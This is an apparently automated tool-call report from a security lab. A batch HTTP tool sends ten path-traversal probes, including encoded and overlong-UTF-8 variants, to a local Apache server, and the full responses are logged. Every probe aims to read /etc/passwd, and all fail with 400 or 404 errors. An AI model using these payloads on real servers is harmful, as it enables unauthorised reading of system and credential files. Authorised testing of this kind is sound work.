# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-11
- **Identifier**: apache_uri_path_traversal_fixe
- **Call ID**: 3IfmDzdZDO3zUtvd07CMQJnXRiP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 8
delay-seconds: 0
https: "no"
max-body-size: 512
method: GET
paths: |-
    /../etc/passwd
    /./etc/passwd
    /%2e%2e/etc/passwd
    /var/www/html/post.php
    /cgi-bin/
    /cgi-bin/test.cgi
    //post.php?id=EternalBlue
    /post.php/.?id=EternalBlue
    /..%2f..%2fetc/passwd
    /%c0%ae%c0%ae/etc/passwd
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/10] /%2e%2e/etc/passwd -> Status: 400, Size: 304 bytes
[info] [6/10] /cgi-bin/test.cgi -> Status: 404, Size: 274 bytes
[info] [4/10] /var/www/html/post.php -> Status: 404, Size: 274 bytes
[info] [5/10] /cgi-bin/ -> Status: 404, Size: 274 bytes
[info] [1/10] /../etc/passwd -> Status: 400, Size: 304 bytes
[info] [2/10] /./etc/passwd -> Status: 404, Size: 274 bytes
[info] [7/10] //post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [8/10] /post.php/.?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [9/10] /..%2f..%2fetc/passwd -> Status: 404, Size: 274 bytes
[info] [10/10] /%c0%ae%c0%ae/etc/passwd -> Status: 404, Size: 274 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 10, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2905389980.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 10
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /%2e%2e/etc/passwd
Status: 400
Size: 304 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 304

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #6 ---
Path: /cgi-bin/test.cgi
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #4 ---
Path: /var/www/html/post.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #5 ---
Path: /cgi-bin/
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #1 ---
Path: /../etc/passwd
Status: 400
Size: 304 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 304

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #2 ---
Path: /./etc/passwd
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #7 ---
Path: //post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)

--- Request #8 ---
Path: /post.php/.?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navba
... (truncated)

--- Request #9 ---
Path: /..%2f..%2fetc/passwd
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #10 ---
Path: /%c0%ae%c0%ae/etc/passwd
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:11:21 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /%2e%2e/etc/passwd                                 400      304       
[info] 6      /cgi-bin/test.cgi                                  404      274       
[info] 4      /var/www/html/post.php                             404      274       
[info] 5      /cgi-bin/                                          404      274       
[info] 1      /../etc/passwd                                     400      304       
[info] 2      /./etc/passwd                                      404      274       
[info] 7      //post.php?id=EternalBlue                          200      7600      
[info] 8      /post.php/.?id=EternalBlue                         200      7600      
[info] 9      /..%2f..%2fetc/passwd                              404      274       
[info] 10     /%c0%ae%c0%ae/etc/passwd                           404      274       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
